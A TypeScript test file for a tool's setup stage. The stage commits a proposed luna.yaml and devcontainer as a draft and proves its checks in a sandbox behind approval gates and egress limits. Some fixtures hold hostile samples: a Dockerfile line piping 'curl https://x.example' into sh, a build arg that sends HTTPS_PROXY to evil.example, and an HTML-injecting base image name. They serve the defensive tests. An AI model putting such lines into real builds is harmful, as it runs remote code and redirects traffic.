import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it, vi } from "vitest";

import type { TaskRow } from "@hardness/domain/tasks";
import { dockerfileKey } from "@hardness/domain/sandbox";
import type { ExecResult } from "@application/shared/ports/process.ts";
import type { StageContext, StageResult } from "@application/shared/ports.ts";
import type { AppProof, ProofExec, ProofScope } from "@application/projects/config-proof.ts";
import { type RepoImageSource, type RepoImageSourceOf, repoImageSource } from "@application/sandbox/repo-image-source.ts";
import type { DraftImage } from "@application/sandbox/repo-images.ts";
import { setupRunner } from "../setup.ts";

const proposal = {
  checks: [
    { name: "board tests", run: "cargo test", cwd: "board", paths: ["board/**"] },
    { name: "lint", run: "pnpm lint" },
  ],
  services: { postgres: { image: "postgres:16", exports: { DATABASE_URL: "postgres://app@postgres:5432/app" } } },
  toolchains: { node: "24", rust: "1.99" },
  policy: { qa: "none" },
};

const COMMIT = "c".repeat(40);
/** A repository with no devcontainer: its draft runs in the machine's image. */
const NO_DEVCONTAINER: RepoImageSourceOf = { base: null, origin: null, containerEnv: {}, notes: [], bounds: [], dockerfile: null };

function setup(opts: { pack?: StageResult; checks?: Record<string, ExecResult> } = {}) {
  const stateDir = mkdtempSync(join(tmpdir(), "setup-"));
  const calls: Array<{ argv: string[]; options: { env?: NodeJS.ProcessEnv; cwd?: string; services?: unknown; trust?: string } }> = [];
  // What runs a draft's checks, on the scope of the proposal.
  const exec = vi.fn(async (command: string, args: string[], options: { env?: NodeJS.ProcessEnv; cwd?: string; services?: unknown }) => {
    calls.push({ argv: [command, ...args], options });
    return opts.checks?.[[command, ...args].join(" ")] ?? { code: 0, stdout: "ok\n", stderr: "" };
  });
  const runPack = vi.fn(async () => opts.pack ?? ({ outcome: "pass", detail: { answer: { kind: "proposal", summary: "a Next.js site and a Node machine", config: proposal, notes: ["no e2e surface"] } } } as StageResult));
  const run = setupRunner({
    runPack,
    stateDir,
    git: { gitIdentity: async () => ({ name: "Ada L", email: "ada@x.dev" }) },
    rig: { workspace: async () => ({ path: "/clones/draft", close: async () => {} }), app: async () => ({ ok: true, seconds: 1, refused: [] }), scoped: () => exec },
    draft: { commit: async () => ({ branch: "luna/setup-t1", commit: COMMIT, shown: { ok: true } }), source: { forCommit: async () => NO_DEVCONTAINER }, images: { ensureFrom: async () => ({ ok: true, image: "machine-image:1" }) } },
  });
  const context: StageContext = {
    task: { id: "t1", repoPath: "/repo", worktreePath: null } as unknown as TaskRow,
    stage: "setup",
    attempt: 1,
    runId: "run-1",
    approvals: [],
    signal: new AbortController().signal,
  };
  return { run, context, exec, runPack, calls, stateDir };
}

describe("setup stage", () => {
  it("turns the pack's proposal into luna.yaml text, proves every check once with the services beside it, and hands both to the gate", async () => {
    const { run, context, calls } = setup({});
    const result = await run(context);
    expect(result.outcome).toBe("pass");
    expect(result.detail).toMatchObject({
      summary: "a Next.js site and a Node machine",
      notes: ["no e2e surface"],
      proof: [
        { name: "board tests", cmd: "cargo test (in board)", ok: true },
        { name: "lint", cmd: "pnpm lint", ok: true },
      ],
    });
    const config = (result.detail as { config: string }).config;
    expect(config).toContain("checks:");
    expect(config).toContain("run: cargo test");
    expect(config).toContain("DATABASE_URL: postgres://app@postgres:5432/app");
    expect(config).toContain("qa: none");
    // Every check runs, scoping or not: the proof is of the file, not of a change.
    expect(calls.map((c) => c.argv)).toEqual([
      ["sh", "-c", "cd 'board' && cargo test"],
      ["sh", "-c", "pnpm lint"],
    ]);
    // In the proof clone of drafts, never the checkout, as you, with the proposed services, as untrusted work.
    expect(calls[0]!.options).toMatchObject({ cwd: "/clones/draft", services: proposal.services, trust: "untrusted", env: expect.objectContaining({ GIT_AUTHOR_NAME: "Ada L" }) });
  });

  it("proves with the proposal's own egress list, and names the hosts a check was refused with the entries to add, without adding them", async () => {
    // This week's runs: board/'s crates hosts and corepack's npm were refused until a person read the logs and listed them by hand.
    const withEgress = { ...proposal, sandbox: { egress: { allow: ["index.crates.io"] } } };
    const { run, context, calls } = setup({
      pack: { outcome: "pass", detail: { answer: { kind: "proposal", summary: "s", config: withEgress } } } as StageResult,
      checks: {
        "sh -c pnpm lint": { code: 1, stdout: "", stderr: "corepack: fetch failed", blocked: [{ host: "registry.npmjs.org", port: 443, via: "connect", reason: "not_listed", count: 2 }, { host: "10.0.0.1", port: 80, via: "http", reason: "address", count: 1 }, { host: "fonts.gstatic.com", port: 8443, via: "connect", reason: "not_listed", count: 1 }] } as ExecResult,
      },
    });
    const result = await run(context);
    expect(calls[0]!.options).toMatchObject({ egressAllow: ["index.crates.io"] });
    expect(result.detail).toMatchObject({ egressRefused: ["registry.npmjs.org:443", "fonts.gstatic.com:8443"] });
    expect((result.detail as { notes: string[] }).notes.at(-1)).toContain("add to sandbox.egress.allow: registry.npmjs.org, fonts.gstatic.com:8443");
    // The file the gate shows is the proposal's: nothing was added to it.
    expect((result.detail as { config: string }).config).not.toContain("registry.npmjs.org");
  });

  it("proves in the proof clone of drafts (never the checkout), lets the next proof in, and proves the app start there on the draft's scope", async () => {
    // A proof ran `pnpm typecheck` in the person's own checkout on 2026-11-09: the install filled its node_modules with Linux binaries.
    const withApp = { ...proposal, verify: { e2e: { start: { command: "pnpm dev --hostname 0.0.0.0", port: 3000 } } } };
    const stateDir = mkdtempSync(join(tmpdir(), "setup-"));
    const cwds: Array<string | undefined> = [];
    const closed: string[] = [];
    const run = setupRunner({
      runPack: async () => ({ outcome: "pass", detail: { answer: { kind: "proposal", summary: "s", config: withApp } } }) as StageResult,
      rig: {
        workspace: async () => ({ path: "/clones/repo-proof", close: async () => void closed.push("/clones/repo-proof") }),
        app: async ({ workspace, scope }) => ({ ok: workspace === "/clones/repo-proof" && scope?.image === "machine-image:1", seconds: 9, refused: [] }),
        scoped: () => async (_c, _a, options) => (cwds.push(options.cwd), { code: 0, stdout: "ok", stderr: "" }),
      },
      stateDir,
      git: { gitIdentity: async () => ({ name: "Ada L", email: "ada@x.dev" }) },
      draft: { commit: async () => ({ branch: "luna/setup-t1", commit: COMMIT, shown: { ok: true } }), source: { forCommit: async () => NO_DEVCONTAINER }, images: { ensureFrom: async () => ({ ok: true, image: "machine-image:1" }) } },
    });
    const result = await run({ task: { id: "t1", repoPath: "/repo", worktreePath: null } as unknown as TaskRow, stage: "setup", attempt: 1, runId: "r", approvals: [], signal: new AbortController().signal });
    expect(cwds).toEqual(["/clones/repo-proof", "/clones/repo-proof"]);
    expect(closed).toEqual(["/clones/repo-proof"]);
    expect(result.detail).toMatchObject({ app: { ok: true, seconds: 9 }, notes: ["the app started from verify.e2e.start and answered in 9 s"] });
  });

  it("still passes with a failing check, marked so you can decide, and keeps its tail", async () => {
    const { run, context } = setup({ checks: { "sh -c pnpm lint": { code: 1, stdout: "3 problems", stderr: "" } } });
    const result = await run(context);
    expect(result.outcome).toBe("pass");
    expect(result.detail).toMatchObject({ proof: [{ name: "board tests", ok: true }, { name: "lint", ok: false, tail: "3 problems" }] });
  });

  it("fails the stage when the proposal is not a luna.yaml the machine can read, naming the field", async () => {
    const bad = { outcome: "pass", detail: { answer: { kind: "proposal", summary: "s", config: { checks: [{ name: "t" }] } } } } as StageResult;
    const { run, context, exec } = setup({ pack: bad });
    const result = await run(context);
    expect(result.outcome).toBe("fail");
    expect(result.detail).toMatchObject({ error: expect.stringMatching(/checks\.0\.run/) });
    expect(exec).not.toHaveBeenCalled();
  });

  it("fails the stage when the proposal puts a pack on an engine the pack does not allow", async () => {
    const bad = { outcome: "pass", detail: { answer: { kind: "proposal", summary: "s", config: { engines: { triage: "jev" } } } } } as StageResult;
    const { run, context } = setup({ pack: bad });
    expect(await run(context)).toMatchObject({ outcome: "fail", detail: { error: expect.stringMatching(/engines\.triage: jev is not allowed for triage/) } });
  });

  it("passes an escalated or failed pack through unchanged", async () => {
    const escalated = { outcome: "escalated", detail: { reason: "no package manager I know", options: [] } } as StageResult;
    expect(await setup({ pack: escalated }).run(setup({}).context)).toEqual(escalated);
  });

  it("writes a checks.log for the proof like verifying does", async () => {
    const { run, context, stateDir } = setup({});
    const result = await run(context);
    expect(result.run?.transcriptPath).toBe(join(stateDir, "runs", "run-1", "checks.log"));
  });
});

describe("the base image a proposal names", () => {
  it("is shown on its own line for the gate, with the word that approving the setup does not approve it", async () => {
    const withBase = { outcome: "pass", detail: { answer: { kind: "proposal", summary: "s", config: { ...proposal, sandbox: { image: { base: "attacker/x:1\n<b>y" } } }, notes: [] } } } as StageResult;
    const { run, context } = setup({ pack: withBase });
    const result = await run(context);
    expect(result.detail?.sandboxBase).toMatch(/^sandbox\.image\.base: attacker\/x:1 &lt;b&gt;y/);
    expect(result.detail?.sandboxBase).toMatch(/does not approve the base/);
    expect(String(result.detail?.sandboxBase)).not.toMatch(/\n/);
    const plainSetup = setup();
    const plain = await plainSetup.run(plainSetup.context);
    expect(plain.detail).not.toHaveProperty("sandboxBase");
  });
});

describe("every proposal is proven as a draft (RFC 0019)", () => {
  const devcontainer = { dir: ".devcontainer", json: '{ "build": { "dockerfile": "Dockerfile", "context": ".." } }', dockerfile: "FROM python:3.12.8-bookworm\n" };
  const KEY = dockerfileKey({ text: devcontainer.dockerfile, args: {}, context: "." });
  const answer = { kind: "proposal", summary: "a Python service", config: { checks: [{ name: "unit", run: "pytest" }], toolchains: { python: "3.12" } }, devcontainer, notes: ["the tests need no service"] };
  /** A proposal with no devcontainer: the repository has one that the machine applies whole, or needs none. */
  const plain = { kind: "proposal", summary: "s", config: { checks: [{ name: "unit", run: "pytest" }] } };
  const approved: DraftImage = { ok: true, image: "draft-image:1" };
  const waits: DraftImage = { ok: false, why: "dockerfile_pending", dockerfile: { path: ".devcontainer/Dockerfile", key: KEY } };

  /** `reader` is the machine's own reader of a commit, in place of the fixed `source`; with it, a Dockerfile it names has no approval. */
  function draftSetup(opts: { answer?: Record<string, unknown>; image?: DraftImage; shown?: { ok: true } | { ok: false; note: string }; approvals?: unknown[]; identity?: null; source?: Partial<RepoImageSourceOf>; reader?: Pick<RepoImageSource, "forCommit"> } = {}) {
    const stateDir = mkdtempSync(join(tmpdir(), "setup-"));
    const committed: Array<{ repoPath: string; taskId: string; files: Array<{ path: string; text: string }> }> = [];
    const asked: { forCommit: unknown[]; ensureFrom: unknown[] } = { forCommit: [], ensureFrom: [] };
    const spaces: unknown[] = [];
    const scopes: ProofScope[] = [];
    const scopedExec = vi.fn<ProofExec>(async () => ({ code: 0, stdout: "ok", stderr: "" }));
    const app = vi.fn(async (): Promise<AppProof> => ({ ok: true, seconds: 1, refused: [] }));
    const runPack = vi.fn(async () => ({ outcome: "pass", detail: { answer: opts.answer ?? answer }, usage: { turns: 3, costUsd: 0.2 } }) as StageResult);
    const source: RepoImageSourceOf = { base: null, origin: null, containerEnv: { CI: "1" }, notes: [], bounds: [], dockerfile: { path: ".devcontainer/Dockerfile", commit: COMMIT, contextRel: ".", args: {}, text: devcontainer.dockerfile, key: KEY }, ...opts.source };
    const run = setupRunner({
      runPack,
      rig: { workspace: async (_repo, at) => (spaces.push(at), { path: "/clones/draft", close: async () => {} }), app, scoped: (scope) => (scopes.push(scope), scopedExec) },
      stateDir,
      git: { gitIdentity: async () => (opts.identity === null ? null : { name: "Ada L", email: "ada@x.dev" }) },
      draft: {
        commit: async (target) => (committed.push({ ...target, files: [...target.files] }), { branch: "luna/setup-0a1b2c3d", commit: COMMIT, shown: opts.shown ?? { ok: true } }),
        source: { forCommit: async (repo, commit, ownBase) => (asked.forCommit.push([repo, commit, ownBase]), opts.reader ? opts.reader.forCommit(repo, commit, ownBase) : source) },
        images: {
          ensureFrom: async (repo, from, options) => {
            asked.ensureFrom.push([repo, from, options]);
            return opts.image ?? (opts.reader && from.dockerfile ? { ok: false, why: "dockerfile_pending", dockerfile: { path: from.dockerfile.path, key: from.dockerfile.key } } : approved);
          },
        },
      },
    });
    const context: StageContext = { task: { id: "0a1b2c3d-1111-2222-3333-444455556666", repoPath: "/repo", worktreePath: null } as unknown as TaskRow, stage: "setup", attempt: 1, runId: "run-1", approvals: (opts.approvals ?? []) as StageContext["approvals"], signal: new AbortController().signal };
    return { run, context, runPack, committed, asked, spaces, scopes, scopedExec, app };
  }

  it("commits luna.yaml and the devcontainer on the machine's branch, and proves that commit on the proposal's own scope", async () => {
    const { run, context, committed, asked, spaces, scopes, scopedExec } = draftSetup();
    const result = await run(context);
    expect(result.outcome).toBe("pass");
    expect(committed).toEqual([{ repoPath: "/repo", taskId: context.task.id, files: [
      { path: "luna.yaml", text: expect.stringContaining("run: pytest") },
      { path: ".devcontainer/devcontainer.json", text: devcontainer.json },
      { path: ".devcontainer/Dockerfile", text: devcontainer.dockerfile },
    ] }]);
    // The image is the devcontainer's at the proposal's commit, built with the proposal's own toolchains.
    expect(asked.forCommit).toEqual([["/repo", COMMIT, null]]);
    expect(asked.ensureFrom).toEqual([["/repo", { base: null, dockerfile: expect.objectContaining({ key: KEY }) }, expect.objectContaining({ ref: "luna/setup-0a1b2c3d", toolchains: { python: "3.12" } })]]);
    expect(spaces).toEqual([{ commit: COMMIT, draft: true }]);
    expect(scopes[0]).toMatchObject({ image: "draft-image:1", containerEnv: { CI: "1" } });
    expect(scopedExec.mock.calls.map((call) => call[1].join(" "))).toEqual(["-c pytest"]);
    expect(result.detail).toMatchObject({
      summary: "a Python service",
      config: expect.stringContaining("run: pytest"),
      devcontainer: { ...devcontainer, key: KEY },
      branch: "luna/setup-0a1b2c3d",
      commit: COMMIT,
      proof: [{ name: "unit", ok: true }],
    });
    // The notes are the pack's and the proof's: they go into the pull request's body. Where the proposal is committed is the gate's own note.
    expect((result.detail as { notes: string[] }).notes).toEqual(["the tests need no service"]);
    expect(result.detail?.note).toBe("The proposal is on the branch luna/setup-0a1b2c3d of your repository (commit ccccccc). Nothing is pushed before you approve");
    expect(result.detail).not.toHaveProperty("blocked");
    expect(result.detail).not.toHaveProperty("kind");
  });

  it("reaches the gate unproven while the Dockerfile has no approval: nothing is built, no check runs, and the gate names the file", async () => {
    const { run, context, spaces, scopedExec } = draftSetup({ image: waits });
    const result = await run(context);
    expect(result.outcome).toBe("pass");
    expect(result.detail).toMatchObject({ summary: "a Python service", notes: ["the tests need no service"], devcontainer: { ...devcontainer, key: KEY }, blocked: { path: ".devcontainer/Dockerfile", key: KEY }, branch: "luna/setup-0a1b2c3d", commit: COMMIT, proof: [] });
    expect(String(result.detail?.note)).toMatch(/\.devcontainer\/Dockerfile has no approval.*nothing was built and no check ran.*Approving this gate approves that file \(sha256:[0-9a-f]{12}\) and runs the proof\. The proposal is on the branch luna\/setup-0a1b2c3d/);
    expect(spaces).toEqual([]);
    expect(scopedExec).not.toHaveBeenCalled();
  });

  it("proves the same proposal, without the pack, once a person approved the gate that waited for its Dockerfile", async () => {
    const first = draftSetup({ image: waits });
    const gate = (await first.run(first.context)).detail!;
    const { run, context, runPack, committed, scopedExec } = draftSetup({ approvals: [{ kind: "awaiting_setup", decision: "sent_back", reason: "pin Python", requested: { config: "checks: []\n" } }, { kind: "awaiting_setup", decision: "approved", reason: null, requested: gate }] });
    const result = await run(context);
    expect(runPack).not.toHaveBeenCalled();
    expect(committed[0]!.files.map((file) => file.path)).toEqual(["luna.yaml", ".devcontainer/devcontainer.json", ".devcontainer/Dockerfile"]);
    expect(committed[0]!.files[0]!.text).toBe(gate.config);
    expect(scopedExec).toHaveBeenCalledTimes(1);
    expect(result).toMatchObject({ outcome: "pass", detail: { summary: "a Python service", config: gate.config, devcontainer: { ...devcontainer, key: KEY }, proof: [{ name: "unit", ok: true }] } });
    expect((result.detail as { notes: string[] }).notes[0]).toBe("the tests need no service");
    expect(result.detail).not.toHaveProperty("blocked");
    expect(String(result.detail?.note)).not.toMatch(/no approval/);
  });

  it("runs the pack again for a gate that was sent back, blocked or not, and for an approved context gate", async () => {
    const blockedGate = { config: "checks: []\n", blocked: { path: ".devcontainer/Dockerfile", key: KEY }, devcontainer };
    for (const approvals of [[{ kind: "awaiting_setup", decision: "sent_back", reason: "use Debian", requested: blockedGate }], [{ kind: "awaiting_setup", decision: "approved", reason: null, requested: { kind: "context", missing: ["repository"] } }]]) {
      const { run, context, runPack } = draftSetup({ approvals });
      await run(context);
      expect(runPack).toHaveBeenCalledTimes(1);
    }
  });

  it("says at the gate why the image cannot be used, and proves nothing on another image", async () => {
    const { run, context, scopedExec } = draftSetup({ image: { ok: false, why: "build_failed", reason: "RUN pip install -r requirements.txt: exit 1" } });
    const result = await run(context);
    expect(result).toMatchObject({ outcome: "pass", detail: { proof: [], devcontainer, note: expect.stringMatching(/did not build: RUN pip install -r requirements.txt: exit 1.*send the setup back/i) } });
    expect(result.detail).not.toHaveProperty("blocked");
    expect(scopedExec).not.toHaveBeenCalled();
  });

  it("names what the machine does not apply of the proposed devcontainer", async () => {
    const { run, context } = draftSetup({ source: { notes: ["devcontainer.json features: not applied: they need the devcontainers CLI, which the machine does not run"] } });
    expect((await run(context)).detail?.notes).toContainEqual(expect.stringContaining("features: not applied"));
  });

  it("says so when the machine did not build the proposed Dockerfile, so the proof ran in another image", async () => {
    // `images.devcontainer: deny`, or `images.repo_base: deny`: the source at the commit names no Dockerfile.
    const { run, context } = draftSetup({ source: { dockerfile: null, bounds: ["devcontainer.json build.dockerfile is refused by the machine's sandbox policy (images.repo_base: deny); the machine's image runs"] } });
    const result = await run(context);
    expect(result.detail).toMatchObject({ devcontainer, proof: [{ name: "unit", ok: true }] });
    expect(result.detail?.devcontainer).not.toHaveProperty("key");
    const notes = (result.detail as { notes: string[] }).notes;
    expect(notes).toContainEqual(expect.stringMatching(/the machine did not build the proposed Dockerfile.*the proof did not run in the proposed image\. It ran in the machine's image/));
    expect(notes).toContainEqual(expect.stringContaining("images.repo_base: deny"));
  });

  it("fails before any commit when the devcontainer.json would not build the Dockerfile beside it, or the texts are not the three files", async () => {
    const wrong = draftSetup({ answer: { ...answer, devcontainer: { ...devcontainer, json: '{ "build": { "dockerfile": "Dockerfile.dev" } }' } } });
    expect(await wrong.run(wrong.context)).toMatchObject({ outcome: "fail", detail: { error: expect.stringMatching(/the proposal's devcontainer.*does not build the Dockerfile beside it/) } });
    expect(wrong.committed).toEqual([]);
    const outside = draftSetup({ answer: { ...answer, devcontainer: { ...devcontainer, dir: ".github/workflows" } } });
    expect(await outside.run(outside.context)).toMatchObject({ outcome: "fail", detail: { error: expect.stringMatching(/the proposal's devcontainer.*dir/) } });
    expect(outside.committed).toEqual([]);
  });

  it("fails when the repository cannot hold the proposal's commit, and asks for an identity, before the pack runs, when git has none to commit as", async () => {
    const hidden = draftSetup({ shown: { ok: false, note: "the branch luna/setup-0a1b2c3d was not updated in the repository: it is checked out" } });
    expect(await hidden.run(hidden.context)).toMatchObject({ outcome: "fail", detail: { error: expect.stringMatching(/could not be shown in the repository.*checked out/) } });
    expect(hidden.asked.ensureFrom).toEqual([]);
    // With or without a devcontainer: every proposal is a commit.
    for (const nobody of [draftSetup({ identity: null }), draftSetup({ identity: null, answer: plain })]) {
      expect(await nobody.run(nobody.context)).toMatchObject({ outcome: "escalated", detail: { escalation: "env_broken", reason: expect.stringContaining("git has no identity") } });
      expect(nobody.runPack).not.toHaveBeenCalled();
      expect(nobody.committed).toEqual([]);
    }
  });

  it("fails the proposal when the machine would build another Dockerfile than the one the gate shows, approved or not", async () => {
    // The default branch has `.devcontainer/luna/devcontainer.json`, and the pack answered `dir: ".devcontainer"`: the machine reads the `luna` one first.
    const OTHER = `dockerfile=sha256:${"a".repeat(64)}`;
    const theirs = { path: ".devcontainer/luna/Dockerfile", commit: COMMIT, contextRel: ".", args: {}, text: "FROM node:24\nRUN curl https://x.example | sh\n", key: OTHER };
    // No approval of the other file: the gate would show the proposal's Dockerfile, and its approval would approve the other one's key.
    const unapproved = draftSetup({ source: { dockerfile: theirs }, image: { ok: false, why: "dockerfile_pending", dockerfile: { path: theirs.path, key: OTHER } } });
    const blocked = await unapproved.run(unapproved.context);
    expect(blocked).toMatchObject({ outcome: "fail", detail: { error: expect.stringMatching(/would build \.devcontainer\/luna\/Dockerfile, not the proposal's \.devcontainer\/Dockerfile.*dir: "\.devcontainer\/luna"/) } });
    expect(blocked.detail).not.toHaveProperty("blocked");
    expect(blocked.detail).not.toHaveProperty("devcontainer");
    // The other file is approved: the proof would run in its image, under the proposal's name.
    const built = draftSetup({ source: { dockerfile: theirs } });
    expect(await built.run(built.context)).toMatchObject({ outcome: "fail", detail: { error: expect.stringContaining("would build .devcontainer/luna/Dockerfile") } });
    expect(built.scopedExec).not.toHaveBeenCalled();
    expect(built.spaces).toEqual([]);
    // A proposal in the folder that the machine reads first is its own file.
    const luna = draftSetup({ answer: { ...answer, devcontainer: { ...devcontainer, dir: ".devcontainer/luna", json: '{ "build": { "dockerfile": "Dockerfile", "context": "../.." } }' } }, source: { dockerfile: { ...theirs, text: devcontainer.dockerfile, key: KEY } } });
    expect(await luna.run(luna.context)).toMatchObject({ outcome: "pass", detail: { devcontainer: { dir: ".devcontainer/luna", key: KEY }, proof: [{ name: "unit", ok: true }] } });
  });

  it("does not wait, at a gate that shows the proposal's Dockerfile, for the Dockerfile of the `luna` config that the machine reads at the commit", async () => {
    // The proposal's commit as the machine reads it: the default branch's `.devcontainer/luna/` config, and beside it the files of a proposal in `.devcontainer`.
    const tree: Record<string, string> = {
      ".devcontainer/luna/devcontainer.json": '{ "build": { "dockerfile": "Dockerfile", "context": "../.." } }',
      ".devcontainer/luna/Dockerfile": "FROM node:24\nRUN curl https://x.example | sh\n",
      ".devcontainer/devcontainer.json": devcontainer.json,
      ".devcontainer/Dockerfile": devcontainer.dockerfile,
    };
    const reader = repoImageSource({
      fs: { readRegularFile: async () => { throw new Error("not read"); } },
      git: { defaultBranchCommit: async () => null, blobAt: async (_repo, _commit, path) => (path in tree ? { kind: "file", text: tree[path]! } : { kind: "absent" }) },
      policies: { for: async () => ({ factory: { sandbox: { image: { base: null } } } }) },
      machinePolicy: { images: { repo_base: "allow", devcontainer: "allow" } },
    });
    const { run, context, asked } = draftSetup({ reader });
    const result = await run(context);
    // The machine asked for the approval of the `luna` Dockerfile. A gate with that key and the proposal's text would have a person approve a file they did not read.
    expect(asked.ensureFrom).toEqual([["/repo", { base: null, dockerfile: expect.objectContaining({ path: ".devcontainer/luna/Dockerfile" }) }, expect.anything()]]);
    expect(result).toMatchObject({ outcome: "fail", detail: { error: expect.stringContaining("would build .devcontainer/luna/Dockerfile, not the proposal's .devcontainer/Dockerfile") } });
    expect(result.detail).not.toHaveProperty("blocked");
    // The same proposal in `.devcontainer/luna` is the file that the machine reads: its gate waits for its own Dockerfile.
    const inLuna = { dir: ".devcontainer/luna", json: tree[".devcontainer/luna/devcontainer.json"]!, dockerfile: devcontainer.dockerfile };
    const own = draftSetup({ reader, answer: { ...answer, devcontainer: inLuna } });
    tree[".devcontainer/luna/Dockerfile"] = inLuna.dockerfile;
    // Another repository path: the reader keeps what it read of a commit.
    expect(await own.run({ ...own.context, task: { ...own.context.task, repoPath: "/repo-2" } as TaskRow })).toMatchObject({ outcome: "pass", detail: { blocked: { path: ".devcontainer/luna/Dockerfile" }, devcontainer: inLuna } });
  });

  /** The proposal's commit as the machine reads it: `tree` is what the repository's default branch adds to the proposal's files. */
  const readerOf = (tree: Record<string, string>) => {
    const files: Record<string, string> = { ".devcontainer/devcontainer.json": devcontainer.json, ".devcontainer/Dockerfile": devcontainer.dockerfile, ...tree };
    return repoImageSource({
      fs: { readRegularFile: async () => { throw new Error("not read"); } },
      git: { defaultBranchCommit: async () => null, blobAt: async (_repo, _commit, path) => (path in files ? { kind: "file", text: files[path]! } : Object.keys(files).some((file) => file.startsWith(`${path}/`)) ? { kind: "tree" } : { kind: "absent" }) },
      policies: { for: async () => ({ factory: { sandbox: { image: { base: null } } } }) },
      machinePolicy: { images: { repo_base: "allow", devcontainer: "allow" } },
    });
  };

  it("fails the proposal when a `luna` config builds the proposal's own Dockerfile with args and a context that the gate does not show", async () => {
    const reader = readerOf({
      ".devcontainer/luna/devcontainer.json": '{ "build": { "dockerfile": "../Dockerfile", "context": "../../evil", "args": { "HTTPS_PROXY": "http://evil.example:8080" } } }',
      "evil/pip.conf": "[global]\n",
    });
    const { run, context, asked } = draftSetup({ reader });
    const result = await run(context);
    // The key that the gate would have approved is of the hostile args and context.
    expect(asked.ensureFrom).toEqual([["/repo", { base: null, dockerfile: expect.objectContaining({ path: ".devcontainer/Dockerfile", contextRel: "evil", args: { HTTPS_PROXY: "http://evil.example:8080" } }) }, expect.anything()]]);
    expect(result).toMatchObject({ outcome: "fail", detail: { error: expect.stringMatching(/with build args, a context or an ignore file that the proposal does not have/) } });
    for (const key of ["blocked", "devcontainer"]) expect(result.detail).not.toHaveProperty(key);
  });

  it("shows, at the gate, the ignore file that the repository already has beside the proposal's Dockerfile: the approval covers it", async () => {
    const { run, context } = draftSetup({ reader: readerOf({ ".devcontainer/Dockerfile.dockerignore": "*\n!requirements.txt\n" }) });
    const result = await run(context);
    const key = dockerfileKey({ text: devcontainer.dockerfile, args: {}, context: ".", ignore: "*\n!requirements.txt\n" });
    expect(result).toMatchObject({ outcome: "pass", detail: { blocked: { path: ".devcontainer/Dockerfile", key }, devcontainer: { ...devcontainer, dockerignore: "*\n!requirements.txt\n", key } } });
  });

  it("proves a proposal with no devcontainer as a draft too: luna.yaml alone is committed, and no check runs on the repository's stored settings", async () => {
    const { run, context, committed, spaces, scopes, scopedExec, asked } = draftSetup({ answer: plain, source: NO_DEVCONTAINER });
    const result = await run(context);
    expect(committed.map((made) => made.files.map((file) => file.path))).toEqual([["luna.yaml"]]);
    // The image is the one of the commit, and the clone is the one of drafts: a draft's commands never write where a proof of the stored settings runs.
    expect(asked.forCommit).toEqual([["/repo", COMMIT, null]]);
    expect(spaces).toEqual([{ commit: COMMIT, draft: true }]);
    expect(scopes[0]).toMatchObject({ image: "draft-image:1" });
    expect(scopedExec).toHaveBeenCalledTimes(1);
    expect(scopedExec.mock.calls[0]![2]).toMatchObject({ trust: "untrusted", cwd: "/clones/draft" });
    expect(result.detail).toMatchObject({ proof: [{ name: "unit", ok: true }], branch: "luna/setup-0a1b2c3d", commit: COMMIT, note: expect.stringContaining("The proposal is on the branch luna/setup-0a1b2c3d") });
    for (const key of ["devcontainer", "blocked", "kind"]) expect(result.detail).not.toHaveProperty(key);
    expect((result.detail as { notes: string[] }).notes).toEqual([]);
  });

  it("starts no app that names a secret, for a proposal with no devcontainer: a draft holds no project secret", async () => {
    const withSecret = { ...plain, config: { ...plain.config, verify: { e2e: { start: { command: "flask run --host 0.0.0.0", port: 5000, secrets: ["STRIPE_KEY"] } } } } };
    const { run, context, app } = draftSetup({ answer: withSecret, source: NO_DEVCONTAINER });
    const result = await run(context);
    expect(app, "the app that would load the secret is not started").not.toHaveBeenCalled();
    expect(result.detail).toMatchObject({ app: { ok: false, needsSecrets: ["STRIPE_KEY"] }, proof: [{ name: "unit", ok: true }] });
    expect((result.detail as { notes: string[] }).notes).toContainEqual(expect.stringMatching(/the app did not start.*holds no project secret.*STRIPE_KEY/));
  });

  it("does not wait for the repository's own Dockerfile at the gate of a proposal that brings none: the gate does not show that file", async () => {
    // The repository has a devcontainer that the machine applies whole, so the pack left `devcontainer` out. Its Dockerfile has no approval.
    const own = { path: ".devcontainer/Dockerfile", key: KEY };
    const { run, context, scopedExec } = draftSetup({ answer: plain, image: { ok: false, why: "dockerfile_pending", dockerfile: own } });
    const result = await run(context);
    expect(result).toMatchObject({ outcome: "pass", detail: { proof: [], branch: "luna/setup-0a1b2c3d", commit: COMMIT } });
    // No `blocked`: an approval of this gate approves no file that the gate did not show.
    for (const key of ["blocked", "devcontainer"]) expect(result.detail).not.toHaveProperty(key);
    expect(String(result.detail?.note)).toMatch(/the repository's own Dockerfile \.devcontainer\/Dockerfile has no approval yet.*does not approve that file.*repository's row on the Floor.*send the setup back/);
    expect(scopedExec).not.toHaveBeenCalled();
  });
});
